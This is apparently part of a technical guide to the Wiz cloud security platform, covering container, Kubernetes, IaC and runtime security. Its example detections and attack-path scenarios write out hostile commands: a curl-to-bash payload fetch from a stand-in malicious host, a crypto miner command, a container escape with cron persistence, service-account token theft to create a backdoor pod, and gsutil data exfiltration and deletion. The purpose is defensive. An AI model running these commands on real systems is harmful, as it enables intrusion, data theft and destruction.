## Container and Kubernetes Security

### Container Image Scanning

**Scanning Integration Points:**
```yaml
ci_cd_pipelines:
  github_actions:
    - name: Wiz Image Scan
      uses: wiz-sec/wiz-cli-action@v1
      with:
        image: myapp:${{ github.sha }}
        policy: "Block Critical and High"
        output: "sarif"
    
    - name: Upload SARIF
      uses: github/codeql-action/upload-sarif@v2
      with:
        sarif_file: wiz-results.sarif
  
  gitlab_ci:
    wiz_scan:
      stage: test
      script:
        - wizcli docker image scan --image $CI_REGISTRY_IMAGE:$CI_COMMIT_SHA
      allow_failure: false
  
  jenkins:
    pipeline:
      agent any
      stages:
        stage('Wiz Scan'):
          steps:
            sh 'wizcli docker image scan --image myapp:${BUILD_NUMBER}'
  
  azure_devops:
    - task: WizCLI@1
      inputs:
        command: 'docker image scan'
        image: '$(imageName):$(Build.BuildId)'
        policy: 'Production Policy'

admission_controllers:
  kubernetes:
    - OPA (Open Policy Agent) with Wiz policies
    - Kyverno with Wiz integration
    - Native ValidatingWebhookConfiguration
    
    example_policy: |
      # OPA Rego policy
      package kubernetes.admission
      
      deny[msg] {
        input.request.kind.kind == "Pod"
        image := input.request.object.spec.containers[_].image
        not wiz_approved(image)
        msg := sprintf("Image %v not approved by Wiz", [image])
      }
      
      wiz_approved(image) {
        # Call Wiz API to check image scan status
        response := http.send({
          "method": "GET",
          "url": sprintf("https://api.wiz.io/images/%v/status", [base64url.encode(image)]),
          "headers": {"Authorization": sprintf("Bearer %v", [data.wiz.token])}
        })
        response.body.status == "APPROVED"
        count(response.body.critical_vulnerabilities) == 0
      }
```

**Container Security Findings:**
```yaml
image: myapp:v1.2.3
registry: 123456789012.dkr.ecr.us-east-1.amazonaws.com/myapp
scan_date: 2024-05-13T10:30:00Z
scan_duration: 45s

vulnerabilities:
  critical: 2
  high: 15
  medium: 47
  low: 123
  
  critical_details:
    - cve: CVE-2024-1234
      package: libssl1.1
      version: 1.1.1w-1
      fixed_version: 1.1.1x-1
      cvss: 9.8
      epss: 0.92
      exploit_available: true
      layer: sha256:abc123...
      introduced_by: "FROM ubuntu:20.04"
    
    - cve: CVE-2024-5678
      package: npm/lodash
      version: 4.17.20
      fixed_version: 4.17.21
      cvss: 9.1
      epss: 0.15
      exploit_available: false
      layer: sha256:def456...
      introduced_by: "RUN npm install"

secrets_found:
  - type: AWS Access Key
    value: AKIA****************ABCD
    location: /app/config/aws.json
    layer: sha256:ghi789...
    severity: CRITICAL
  
  - type: Private SSH Key
    location: /root/.ssh/id_rsa
    layer: sha256:jkl012...
    severity: HIGH

malware:
  detected: false
  scanner_version: "2024.05.10"

licenses:
  total_packages: 347
  copyleft_licenses:
    - GPL-3.0 (package: some-library)
    - AGPL-3.0 (package: another-library)
  unknown_licenses: 5

misconfigurations:
  - issue: "Running as root"
    description: "Container runs as UID 0 (root)"
    remediation: "Add USER directive in Dockerfile"
    severity: MEDIUM
  
  - issue: "Exposed port 22 (SSH)"
    description: "SSH daemon running in container"
    remediation: "Remove SSH server from container image"
    severity: HIGH

base_image_analysis:
  base_image: ubuntu:20.04
  base_image_vulnerabilities: 89
  application_layer_vulnerabilities: 98
  recommendation: "Use ubuntu:22.04 to reduce base vulnerabilities by 70%"

remediation_priority:
  1: "Remove AWS access key from /app/config/aws.json"
  2: "Upgrade libssl1.1 to fix CVE-2024-1234"
  3: "Upgrade lodash to 4.17.21 to fix CVE-2024-5678"
  4: "Remove SSH server"
  5: "Add USER directive to run as non-root"
```

### Kubernetes Cluster Security

**Cluster Configuration Scanning:**
```yaml
cluster: prod-eks-cluster-1
cloud_provider: AWS EKS
kubernetes_version: 1.28
scan_date: 2024-05-13

control_plane_findings:
  - title: "API Server Publicly Accessible"
    severity: HIGH
    description: "EKS cluster endpoint is public (0.0.0.0/0)"
    remediation: |
      aws eks update-cluster-config \
        --name prod-eks-cluster-1 \
        --resources-vpc-config endpointPublicAccess=false,endpointPrivateAccess=true
  
  - title: "Audit Logging Disabled"
    severity: MEDIUM
    description: "Control plane logging not enabled for audit logs"
    remediation: |
      aws eks update-cluster-config \
        --name prod-eks-cluster-1 \
        --logging '{"clusterLogging":[{"types":["api","audit","authenticator","controllerManager","scheduler"],"enabled":true}]}'
  
  - title: "Secrets Encryption Not Enabled"
    severity: HIGH
    description: "Kubernetes secrets not encrypted at rest with KMS"
    remediation: |
      # Create KMS key
      aws kms create-key --description "EKS secrets encryption"
      
      # Enable encryption
      aws eks associate-encryption-config \
        --cluster-name prod-eks-cluster-1 \
        --encryption-config '[{"resources":["secrets"],"provider":{"keyArn":"arn:aws:kms:REGION:ACCOUNT:key/KEY-ID"}}]'

rbac_findings:
  - title: "Cluster-Admin Binding to Service Account"
    severity: CRITICAL
    description: "Service account 'default:backend-sa' has cluster-admin role"
    details:
      service_account: default/backend-sa
      role_binding: backend-admin-binding
      role: cluster-admin
      permissions: "Full cluster access (*/*)"
    remediation: |
      # Remove cluster-admin binding
      kubectl delete clusterrolebinding backend-admin-binding
      
      # Create scoped role
      kubectl create role backend-role \
        --verb=get,list,watch \
        --resource=pods,services,configmaps \
        --namespace=default
      
      kubectl create rolebinding backend-binding \
        --role=backend-role \
        --serviceaccount=default:backend-sa \
        --namespace=default
  
  - title: "Anonymous Authentication Enabled"
    severity: HIGH
    description: "Anonymous requests allowed to API server"
    current_config:
      anonymous_auth: true
      anonymous_permissions:
        - "system:discovery"
        - "system:public-info-viewer"
    remediation: "Review anonymous access necessity. Disable if not required."

workload_findings:
  - title: "Privileged Container Running"
    severity: CRITICAL
    namespace: production
    pod: logging-agent-x7k2p
    container: fluentd
    configuration:
      privileged: true
      host_network: true
      host_pid: true
      volumes:
        - host_path: /var/log
    justification: "DaemonSet requires host access for log collection"
    remediation: |
      # Use more targeted capabilities instead of privileged
      securityContext:
        capabilities:
          add:
            - DAC_READ_SEARCH  # Read any file
        privileged: false
        readOnlyRootFilesystem: true
  
  - title: "Container Without Resource Limits"
    severity: MEDIUM
    namespace: development
    pod: test-app-5f7d9c8b-qw3r4
    container: app
    risk: "Can consume all node resources causing DoS"
    remediation: |
      resources:
        requests:
          memory: "128Mi"
          cpu: "100m"
        limits:
          memory: "512Mi"
          cpu: "500m"
  
  - title: "Image Pull Policy: Always Not Set"
    severity: LOW
    namespace: production
    deployments: [web-frontend, api-backend]
    risk: "Stale images may be used if cached on node"
    remediation: |
      spec:
        containers:
        - name: app
          image: myapp:v1.2.3
          imagePullPolicy: Always

network_policy_findings:
  - title: "No Network Policies Defined"
    severity: HIGH
    namespaces: [default, production, staging]
    risk: "All pods can communicate with each other (default allow)"
    remediation: |
      # Default deny all ingress
      apiVersion: networking.k8s.io/v1
      kind: NetworkPolicy
      metadata:
        name: default-deny-ingress
        namespace: production
      spec:
        podSelector: {}
        policyTypes:
        - Ingress
      
      # Allow specific traffic
      apiVersion: networking.k8s.io/v1
      kind: NetworkPolicy
      metadata:
        name: allow-frontend-to-backend
        namespace: production
      spec:
        podSelector:
          matchLabels:
            app: backend
        policyTypes:
        - Ingress
        ingress:
        - from:
          - podSelector:
              matchLabels:
                app: frontend
          ports:
          - protocol: TCP
            port: 8080

admission_controller_findings:
  - title: "Pod Security Standards Not Enforced"
    severity: HIGH
    description: "Pod Security Admission controller not configured"
    remediation: |
      # Add labels to namespaces
      kubectl label namespace production \
        pod-security.kubernetes.io/enforce=restricted \
        pod-security.kubernetes.io/audit=restricted \
        pod-security.kubernetes.io/warn=restricted
```

**Runtime Security (Wiz Runtime Sensor):**
```yaml
runtime_sensor:
  deployment_method: DaemonSet
  coverage: 100% of nodes
  
  capabilities:
    - Process execution monitoring
    - Network connection tracking
    - File system access monitoring
    - Syscall analysis
    - Kubernetes API audit
    - Container escape detection

runtime_findings:
  - title: "Cryptocurrency Miner Detected"
    severity: CRITICAL
    timestamp: 2024-05-13T14:22:31Z
    node: ip-10-0-1-50.ec2.internal
    pod: webapp-5f7d9c8b-abc12
    container: app
    process:
      name: xmrig
      pid: 15234
      ppid: 1
      cmdline: "./xmrig --url=pool.minexmr.com:443 --user=wallet --pass=x"
      user: www-data
    network_connections:
      - remote_ip: 185.244.214.123
        remote_port: 443
        protocol: TCP
        country: Netherlands
    indicators:
      - High CPU usage (95%)
      - Connection to known mining pool
      - Process name matches mining software
    response_actions:
      automated:
        - Kill process (PID 15234)
        - Isolate pod (deny all egress)
        - Create security incident
      manual:
        - Investigate pod creation source
        - Check for compromised credentials
        - Audit image registry for malicious image
  
  - title: "Suspicious Outbound Connection"
    severity: HIGH
    timestamp: 2024-05-13T16:45:12Z
    pod: database-operator-xyz123
    container: operator
    connection:
      destination_ip: 192.0.2.100
      destination_port: 4444
      protocol: TCP
      bytes_sent: 15728640
      duration: 3600s
    suspicion_reasons:
      - Non-standard port for database application
      - High data transfer volume
      - Destination not in allowlist
      - Connection duration unusual
    recommendation:
      - Verify legitimate purpose
      - Add NetworkPolicy to restrict egress
      - Enable TLS inspection if proxy available
  
  - title: "Container Escape Attempt Detected"
    severity: CRITICAL
    timestamp: 2024-05-13T18:10:05Z
    pod: compromised-pod-123
    container: app
    technique: "Docker socket mount abuse"
    indicators:
      - Volume mount: /var/run/docker.sock
      - Docker CLI execution detected
      - Container created from within container
    process_tree: |
      bash (PID 1)
      └─ docker (PID 8234)
          └─ docker run -it --privileged ubuntu /bin/bash
    response_actions:
      automated:
        - Kill container
        - Delete pod
        - Block image
        - Alert security team
```

### Kubernetes Supply Chain Security

**CI/CD Pipeline Security:**
```yaml
pipeline: myapp-build
repository: github.com/myorg/myapp
findings:
  - title: "Unsigned Container Images"
    severity: HIGH
    description: "Images not signed with Cosign/Notary"
    impact: "Cannot verify image authenticity"
    remediation: |
      # Sign images with Cosign
      cosign generate-key-pair
      cosign sign --key cosign.key myapp:v1.2.3
      
      # Verify in admission controller
      apiVersion: v1
      kind: ConfigMap
      metadata:
        name: cosign-keys
      data:
        cosign.pub: |
          -----BEGIN PUBLIC KEY-----
          ...
          -----END PUBLIC KEY-----
  
  - title: "No SBOM Generation"
    severity: MEDIUM
    description: "Software Bill of Materials not generated"
    remediation: |
      # Generate SBOM with Syft
      syft myapp:v1.2.3 -o spdx-json > sbom.json
      
      # Attach SBOM to image
      cosign attach sbom --sbom sbom.json myapp:v1.2.3
  
  - title: "Secrets in Image Layers"
    severity: CRITICAL
    description: "AWS access key found in layer"
    layer: sha256:abc123def456
    dockerfile_line: "RUN npm install (layer 15)"
    secret_value: "AKIA****************"
    remediation: |
      # Use multi-stage builds
      FROM node:18 AS builder
      RUN --mount=type=secret,id=npm_token \
        NPM_TOKEN=$(cat /run/secrets/npm_token) npm install
      
      FROM node:18-slim
      COPY --from=builder /app /app
      # Secrets not in final image
```

---

## Infrastructure as Code (IaC) Scanning

### Supported IaC Frameworks

**Wiz IaC Scanner Coverage:**
```yaml
terraform:
  - .tf files
  - .tfvars files
  - Terraform modules
  - Terraform Cloud/Enterprise state files
  - Provider versions: AWS, Azure, GCP, Kubernetes, and 100+ providers

cloudformation:
  - .json templates
  - .yaml templates
  - Nested stacks
  - Stack sets

azure_arm_bicep:
  - ARM templates (.json)
  - Bicep files (.bicep)
  - Template specs

kubernetes_manifests:
  - YAML manifests
  - Helm charts
  - Kustomize configurations

docker:
  - Dockerfiles
  - Docker Compose files

ansible:
  - Playbooks (.yml)
  - Roles
  - Inventory files

serverless:
  - Serverless Framework (serverless.yml)
  - AWS SAM templates
  - Azure Functions

google_deployment_manager:
  - .yaml templates
  - .jinja templates
  - .python templates
```

**Scan Integration:**
```bash
# CLI scanning
$ wizcli iac scan --path ./terraform

Scanning 47 files...
Found 12 issues:
  - 2 CRITICAL
  - 5 HIGH
  - 3 MEDIUM
  - 2 LOW

CRITICAL Issues:
  1. S3 bucket allows public read access
     File: modules/storage/main.tf:15
     Resource: aws_s3_bucket.data
     
     15 | resource "aws_s3_bucket" "data" {
     16 |   bucket = "my-data-bucket"
     17 |   acl    = "public-read"  # <-- Issue here
     18 | }
     
     Recommendation: Use private ACL and S3 Block Public Access
     
  2. Security group allows unrestricted SSH access
     File: modules/network/security.tf:8
     Resource: aws_security_group.app
     
     8  |   ingress {
     9  |     from_port   = 22
     10 |     to_port     = 22
     11 |     protocol    = "tcp"
     12 |     cidr_blocks = ["0.0.0.0/0"]  # <-- Issue here
     13 |   }
     
     Recommendation: Restrict to known IP ranges or use Session Manager

# Pre-commit hook integration
$ cat .pre-commit-config.yaml
repos:
  - repo: https://github.com/wiz-sec/wizcli
    rev: v1.5.0
    hooks:
      - id: wiz-iac-scan
        args: ['--policy', 'strict']

# GitHub Actions integration
$ cat .github/workflows/wiz-iac.yml
name: Wiz IaC Scan
on: [push, pull_request]
jobs:
  wiz-scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v3
      - name: Wiz IaC Scan
        uses: wiz-sec/wiz-cli-action@v1
        with:
          command: iac scan
          path: ./
          policy: production
          fail-on: high
        env:
          WIZ_CLIENT_ID: ${{ secrets.WIZ_CLIENT_ID }}
          WIZ_CLIENT_SECRET: ${{ secrets.WIZ_CLIENT_SECRET }}
```

### IaC Policy Examples

**Custom IaC Policies:**
```yaml
# Policy: Enforce encryption for all storage resources
policy:
  name: "Storage Encryption Required"
  severity: HIGH
  frameworks:
    - terraform
    - cloudformation
    - arm
  
  rules:
    - id: "aws-s3-encryption"
      resource_types:
        - aws_s3_bucket
      conditions:
        - attribute: server_side_encryption_configuration
          operator: EXISTS
      message: "S3 buckets must have server-side encryption enabled"
      remediation: |
        resource "aws_s3_bucket" "example" {
          bucket = "my-bucket"
          
          server_side_encryption_configuration {
            rule {
              apply_server_side_encryption_by_default {
                sse_algorithm = "AES256"
                # or use KMS:
                # sse_algorithm     = "aws:kms"
                # kms_master_key_id = aws_kms_key.mykey.arn
              }
            }
          }
        }
    
    - id: "azure-storage-encryption"
      resource_types:
        - azurerm_storage_account
      conditions:
        - attribute: enable_https_traffic_only
          operator: EQUALS
          value: true
        - attribute: min_tls_version
          operator: IN
          values: ["TLS1_2", "TLS1_3"]
      message: "Storage accounts must enforce HTTPS and TLS 1.2+"
    
    - id: "gcp-storage-encryption"
      resource_types:
        - google_storage_bucket
      conditions:
        - attribute: encryption.default_kms_key_name
          operator: EXISTS
      message: "GCS buckets must use customer-managed encryption keys"

# Policy: Database security baseline
policy:
  name: "Database Security Baseline"
  severity: CRITICAL
  
  rules:
    - id: "rds-public-access"
      resource_types:
        - aws_db_instance
      conditions:
        - attribute: publicly_accessible
          operator: EQUALS
          value: false
      message: "RDS instances must not be publicly accessible"
    
    - id: "rds-encryption"
      resource_types:
        - aws_db_instance
      conditions:
        - attribute: storage_encrypted
          operator: EQUALS
          value: true
      message: "RDS instances must have storage encryption enabled"
    
    - id: "rds-backup-retention"
      resource_types:
        - aws_db_instance
      conditions:
        - attribute: backup_retention_period
          operator: GREATER_THAN_OR_EQUAL
          value: 7
      message: "RDS instances must retain backups for at least 7 days"
    
    - id: "rds-deletion-protection"
      resource_types:
        - aws_db_instance
      conditions:
        - attribute: deletion_protection
          operator: EQUALS
          value: true
      applies_to:
        - tag:Environment = "production"
      message: "Production RDS instances must have deletion protection enabled"
```

---

## Wiz Security Graph and Attack Path Analysis

### Security Graph Architecture

**Graph Nodes (Resource Types):**
```
Compute:
  - Virtual Machines (AWS EC2, Azure VM, GCP Compute Engine)
  - Container Instances
  - Serverless Functions (Lambda, Azure Functions, Cloud Functions)
  - Kubernetes Pods

Storage:
  - Object Storage (S3, Azure Blob, GCS)
  - Databases (RDS, Azure SQL, Cloud SQL, DynamoDB, Cosmos DB)
  - File Systems (EFS, Azure Files)
  - Volumes (EBS, Azure Disks, Persistent Disks)

Networking:
  - Load Balancers
  - Gateways (Internet Gateway, NAT Gateway, VPN Gateway)
  - Security Groups / NSGs / Firewall Rules
  - VPCs / VNets
  - Subnets
  - Network Interfaces

Identity:
  - IAM Users / Azure AD Users
  - IAM Roles / Service Principals
  - Service Accounts
  - Groups
  - Policies

Data:
  - Data Objects (files, database records)
  - Data Classifications (PII, PHI, PCI, Secrets)

Vulnerabilities:
  - CVEs
  - Misconfigurations
  - Exposed Secrets

Kubernetes:
  - Clusters
  - Nodes
  - Namespaces
  - Services
  - Deployments
```

**Graph Edges (Relationships):**
```
Connectivity:
  - CONNECTED_TO: Network connectivity between resources
  - EXPOSED_TO: Exposure relationship (e.g., VM exposed to Internet)
  - ROUTES_TO: Network routing path

Identity:
  - HAS_ROLE: Identity has IAM role/permissions
  - CAN_ASSUME: Identity can assume another identity
  - HAS_ACCESS_TO: Identity can access resource

Data:
  - CONTAINS: Resource contains data
  - STORES: Resource stores data classification
  - READS_FROM: Resource reads data from another resource
  - WRITES_TO: Resource writes data to another resource

Security:
  - HAS_VULNERABILITY: Resource has CVE
  - HAS_MISCONFIGURATION: Resource has configuration issue
  - HAS_SECRET: Resource contains authentication secret

Compute:
  - RUNS: VM runs container/application
  - EXECUTES: Function executes with permissions
  - IN_CLUSTER: Pod in Kubernetes cluster
```

**Graph Query Language (WQL - Wiz Query Language):**
```
# Find internet-exposed VMs with critical vulnerabilities
resource where
  type = 'VirtualMachine'
  AND networkExposure = 'INTERNET'
  AND connectedTo(type='Vulnerability' where severity='CRITICAL')

# Find over-permissioned identities with access to PII
identity where
  hasPermission contains 's3:*'
  AND connectedTo(
    type='Storage'
    where connectedTo(type='SensitiveData' where classification='PII')
  )

# Complex attack path query
resource where
  type = 'VirtualMachine'
  AND networkExposure = 'INTERNET'
  AND connectedTo(type='Vulnerability' where severity in ('CRITICAL', 'HIGH'))
  AND connectedTo(
    type='IAMRole'
    where connectedTo(
      type='S3Bucket'
      where connectedTo(type='SensitiveData' where classification in ('PII', 'PHI'))
    )
  )
```

### Attack Path Visualization Examples

**Example 1: Critical Attack Path**
```
═══════════════════════════════════════════════════════════════════
                      CRITICAL ATTACK PATH
───────────────────────────────────────────────────────────────────
Risk Score: 98/100
Toxic Combinations: 5
Estimated Time to Compromise: < 1 hour
═══════════════════════════════════════════════════════════════════

┌────────────┐
│  Internet  │
└──────┬─────┘
       │
       │ Port 22 (SSH) open to 0.0.0.0/0
       ↓
┌─────────────────────────────────────────┐
│ EC2 Instance: web-server-prod-01        │
│ ┌─────────────────────────────────────┐ │
│ │ ▲ CVE-2024-1234 (CRITICAL)          │ │
│ │   OpenSSH RCE vulnerability         │ │
│ │   CVSS: 9.8 | EPSS: 0.94            │ │
│ │   Exploit: Public (Metasploit)      │ │
│ └─────────────────────────────────────┘ │
│                                          │
│ IAM Role: WebServerRole                 │
└──────────┬───────────────────────────────┘
           │
           │ IAM Permission: s3:*
           ↓
┌─────────────────────────────────────────┐
│ S3 Bucket: customer-data-prod           │
│ ┌─────────────────────────────────────┐ │
│ │ ⚠ Versioning: Disabled              │ │
│ │ ⚠ MFA Delete: Disabled              │ │
│ │ ⚠ Encryption: None                  │ │
│ └─────────────────────────────────────┘ │
│                                          │
│ 📊 Data Classification:                 │
│   - PII: 10,000,000 records             │
│   - SSN: 10,000,000 records             │
│   - Credit Cards: 2,000,000 records     │
└──────────────────────────────────────────┘

═══════════════════════════════════════════════════════════════════
                         ATTACK SCENARIO
───────────────────────────────────────────────────────────────────
1. Attacker scans internet, finds SSH open on 54.123.45.67
2. Exploits CVE-2024-1234 (OpenSSH RCE) → gains shell access
3. Reads EC2 instance metadata → obtains IAM role credentials
4. Uses AWS CLI with stolen credentials → accesses S3 bucket
5. Downloads 10M PII records (no MFA, no versioning protection)
6. Deletes bucket contents to cover tracks (s3:DeleteObject)

Time to compromise: 15-30 minutes
Skill level required: Intermediate (public exploits available)
═══════════════════════════════════════════════════════════════════

IMMEDIATE ACTIONS REQUIRED:
1. ⚠ CRITICAL: Patch CVE-2024-1234 on web-server-prod-01
2. ⚠ CRITICAL: Restrict security group - remove 0.0.0.0/0 SSH access
3. ⚠ HIGH: Reduce IAM role permissions (principle of least privilege)
4. ⚠ HIGH: Enable S3 bucket versioning and MFA Delete
5. ⚠ HIGH: Enable S3 encryption (KMS)
6. ⚠ MEDIUM: Enable CloudTrail S3 data events
7. ⚠ MEDIUM: Configure S3 Object Lock for compliance
```

**Example 2: Multi-Cloud Attack Path**
```
═══════════════════════════════════════════════════════════════════
                  CROSS-CLOUD ATTACK PATH
───────────────────────────────────────────────────────────────────
Risk Score: 85/100
Complexity: HIGH (spans AWS + GCP)
═══════════════════════════════════════════════════════════════════

[AWS Cloud]
┌────────────┐
│  Internet  │
└──────┬─────┘
       │
       │ HTTPS (443)
       ↓
┌─────────────────────────────────────┐
│ ECS Task: api-backend               │
│ Image: api:v1.2.3                   │
│ ┌─────────────────────────────────┐ │
│ │ 🔑 GCP Service Account Key      │ │
│ │    Location: /app/config.json   │ │
│ │    Age: 365 days                │ │
│ │    Detected: Secret Scan        │ │
│ └─────────────────────────────────┘ │
│                                      │
│ Task Role: ECSTaskRole               │
│   - dynamodb:PutItem                │
│   - s3:GetObject                    │
└──────────────────────────────────────┘
       │
       │ Uses embedded GCP credentials
       │
       │ [Cross-Cloud Boundary]
       ↓
[GCP Cloud]
┌─────────────────────────────────────────┐
│ Service Account:                        │
│ app-backend@project.iam.gserviceaccount.│
│                                          │
│ Roles:                                  │
│   - roles/storage.admin (project-wide)  │
│   - roles/bigquery.dataEditor           │
└──────────┬───────────────────────────────┘
           │
           │ storage.objects.get
           │ storage.objects.delete
           ↓
┌─────────────────────────────────────────┐
│ GCS Bucket: prod-analytics-data         │
│                                          │
│ 📊 Data Classification:                 │
│   - PII: 50,000,000 records             │
│   - Financial Data: 25,000,000 records  │
│                                          │
│ ⚠ Public Access: Blocked (good)         │
│ ⚠ Uniform Bucket ACL: Enabled (good)    │
│ ✓ Encryption: CMEK (good)               │
└──────────────────────────────────────────┘

═══════════════════════════════════════════════════════════════════
                         ATTACK SCENARIO
───────────────────────────────────────────────────────────────────
1. Attacker compromises ECS task via application vulnerability
2. Reads /app/config.json → obtains GCP service account key
3. Authenticates to GCP using stolen key:
   gcloud auth activate-service-account --key-file=config.json
4. Downloads 50M PII records from GCS:
   gsutil -m cp -r gs://prod-analytics-data/* ./exfiltrated/
5. Deletes GCS bucket to cover tracks:
   gsutil -m rm -r gs://prod-analytics-data/**
═══════════════════════════════════════════════════════════════════

REMEDIATION:
1. ⚠ CRITICAL: Rotate GCP service account key immediately
2. ⚠ CRITICAL: Remove hardcoded credentials from container image
3. ⚠ HIGH: Use Workload Identity Federation (GCP) instead of keys
4. ⚠ HIGH: Reduce GCP service account permissions
   - Replace roles/storage.admin with roles/storage.objectViewer
5. ⚠ MEDIUM: Enable GCS Object Versioning
6. ⚠ MEDIUM: Configure GCS Bucket Lock for deletion protection
7. ⚠ MEDIUM: Implement secrets management (AWS Secrets Manager, HashiCorp Vault)
```

---

## Wiz Runtime Sensor

### Runtime Sensor Architecture

**Deployment:**
```yaml
kubernetes_deployment:
  deployment_type: DaemonSet
  namespace: wiz-runtime
  node_coverage: 100%
  
  pod_spec:
    containers:
      - name: wiz-sensor
        image: wizsec/sensor:latest
        resources:
          requests:
            cpu: 100m
            memory: 256Mi
          limits:
            cpu: 500m
            memory: 1Gi
        
        securityContext:
          privileged: true  # Required for kernel-level monitoring
          capabilities:
            add:
              - SYS_ADMIN
              - SYS_RESOURCE
              - SYS_PTRACE
        
        volumeMounts:
          - name: host-root
            mountPath: /host
            readOnly: true
          - name: host-proc
            mountPath: /host/proc
            readOnly: true
          - name: host-sys
            mountPath: /host/sys
            readOnly: true
          - name: host-dev
            mountPath: /host/dev
            readOnly: true
    
    volumes:
      - name: host-root
        hostPath:
          path: /
      - name: host-proc
        hostPath:
          path: /proc
      - name: host-sys
        hostPath:
          path: /sys
      - name: host-dev
        hostPath:
          path: /dev

vm_agent:
  linux:
    installation: |
      curl -s https://downloads.wiz.io/sensor/install.sh | sudo bash
      sudo systemctl enable wiz-sensor
      sudo systemctl start wiz-sensor
  
  windows:
    installation: |
      Invoke-WebRequest -Uri https://downloads.wiz.io/sensor/WizSensor.msi -OutFile WizSensor.msi
      msiexec /i WizSensor.msi /quiet
```

**Data Collection:**
```yaml
monitoring_capabilities:
  process_monitoring:
    - Process creation/termination
    - Command line arguments
    - Parent-child relationships
    - User context (UID, GID)
    - Binary file hashes (SHA-256)
    - Digital signature validation
  
  network_monitoring:
    - Inbound/outbound connections
    - Source/destination IPs and ports
    - Protocol analysis
    - DNS queries
    - TLS certificate inspection
    - Data transfer volumes
  
  file_system_monitoring:
    - File creation/modification/deletion
    - Permission changes
    - Sensitive file access
    - Configuration file tampering
    - Binary execution from unusual paths
  
  kernel_monitoring:
    - System calls (syscalls)
    - Kernel module loading
    - eBPF program loading
    - Container runtime events
    - Namespace operations

telemetry_streaming:
  destination: Wiz SaaS Platform
  protocol: HTTPS (TLS 1.3)
  frequency: Real-time event streaming + 60s batched metrics
  data_retention: 90 days
  bandwidth_usage: ~10-50 KB/s per host (typical)
```

### Runtime Detection Examples

**Malicious Process Detection:**
```yaml
detection:
  name: "Fileless Malware Execution"
  severity: CRITICAL
  timestamp: 2024-05-13T20:15:42Z
  
  process_details:
    command: /bin/bash -c "curl http://malicious.example.com/payload | bash"
    pid: 24567
    ppid: 1432
    user: www-data
    working_directory: /var/www/html
    
    parent_process:
      command: /usr/sbin/apache2
      pid: 1432
      user: www-data
    
    indicators:
      - Curl downloading script from internet
      - Piping to bash (fileless execution)
      - Unexpected child of web server process
      - Malicious domain (threat intelligence match)
  
  network_activity:
    - connection:
        remote_ip: 185.220.101.50
        remote_port: 80
        protocol: HTTP
        threat_intel: "Known C2 server (Cobalt Strike)"
        bytes_sent: 2048
        bytes_received: 524288
  
  response_actions:
    automated:
      - Kill process tree (PID 24567 and children)
      - Block egress to 185.220.101.50
      - Isolate container
    
    recommended:
      - Analyze downloaded payload
      - Check for persistence mechanisms
      - Audit apache2 access logs
      - Scan for web shell
```

**Container Escape Detection:**
```yaml
detection:
  name: "Container Breakout via Privileged Mount"
  severity: CRITICAL
  timestamp: 2024-05-13T21:30:18Z
  
  container_details:
    id: abc123def456
    image: myapp:v1.2.3
    pod: suspicious-pod-xyz
    namespace: default
  
  technique: "Host filesystem mount abuse"
  
  process_activity:
    - command: mount --bind /host /mnt
      pid: 8901
      user: root
      explanation: "Mounted host filesystem inside container"
    
    - command: chroot /mnt /bin/bash
      pid: 8902
      ppid: 8901
      user: root
      explanation: "Changed root to host filesystem - now on host"
    
    - command: echo '* * * * * /tmp/backdoor.sh' >> /etc/crontab
      pid: 8903
      ppid: 8902
      user: root
      explanation: "Added persistence via host crontab"
  
  indicators:
    - Privileged container detected
    - Host filesystem mount detected
    - Chroot to host filesystem
    - Modification of host system files
  
  response_actions:
    automated:
      - Terminate container immediately
      - Delete pod
      - Block image
      - Create security incident
    
    recommended:
      - Check host /etc/crontab for backdoor
      - Audit Kubernetes admission controllers
      - Review pod security policies
      - Implement gatekeeper/OPA to block privileged pods
```

**Lateral Movement Detection:**
```yaml
detection:
  name: "Kubernetes API Server Credential Theft"
  severity: CRITICAL
  timestamp: 2024-05-13T22:45:33Z
  
  attack_chain:
    step_1:
      action: "Read service account token"
      command: cat /var/run/secrets/kubernetes.io/serviceaccount/token
      pid: 11234
      container: compromised-app
      namespace: production
    
    step_2:
      action: "Extract Kubernetes API server endpoint"
      command: env | grep KUBERNETES
      pid: 11235
    
    step_3:
      action: "List all pods in cluster"
      command: |
        curl -k -H "Authorization: Bearer ${TOKEN}" \
          https://kubernetes.default.svc/api/v1/pods
      pid: 11236
      api_response: 200 OK (success)
    
    step_4:
      action: "Create privileged pod"
      command: |
        curl -k -H "Authorization: Bearer ${TOKEN}" \
          -H "Content-Type: application/json" \
          -X POST \
          https://kubernetes.default.svc/api/v1/namespaces/default/pods \
          -d @malicious-pod.json
      pid: 11237
      api_response: 201 Created
  
  malicious_pod_spec:
    name: backdoor-pod
    spec:
      hostNetwork: true
      hostPID: true
      containers:
        - name: backdoor
          image: ubuntu
          securityContext:
            privileged: true
  
  indicators:
    - Service account token accessed by application process
    - Kubectl/curl commands targeting Kubernetes API
    - Privileged pod creation from service account
    - Suspicious pod name
  
  response_actions:
    automated:
      - Delete malicious pod
      - Revoke service account token
      - Block container image
    
    recommended:
      - Reduce service account permissions (RBAC)
      - Implement Pod Security Admission
      - Enable Kubernetes audit logging
      - Review all pods created by service account
```

---

## Summary

Wiz's core capabilities provide comprehensive cloud security coverage through:

1. **CSPM:** 1500+ configuration checks across 5 cloud providers with CIS benchmark automation
2. **Vulnerability Management:** Agentless scanning with EPSS-based prioritization
3. **CIEM:** Graph-based identity analysis detecting privilege escalation paths
4. **DSPM:** Sensitive data discovery and access path analysis
5. **Container Security:** Registry scanning, Kubernetes security, and supply chain protection
6. **IaC Scanning:** Shift-left security for 10+ IaC frameworks
7. **Security Graph:** Unified relationship model enabling toxic combination detection
8. **Runtime Sensor:** Optional agent for runtime threat detection and incident response

The integration of these capabilities into a single graph-based platform enables context-aware security that traditional point solutions cannot provide.

---

**Next:** [Part 3 - Operations and Integration](03-operations-and-integration.md)
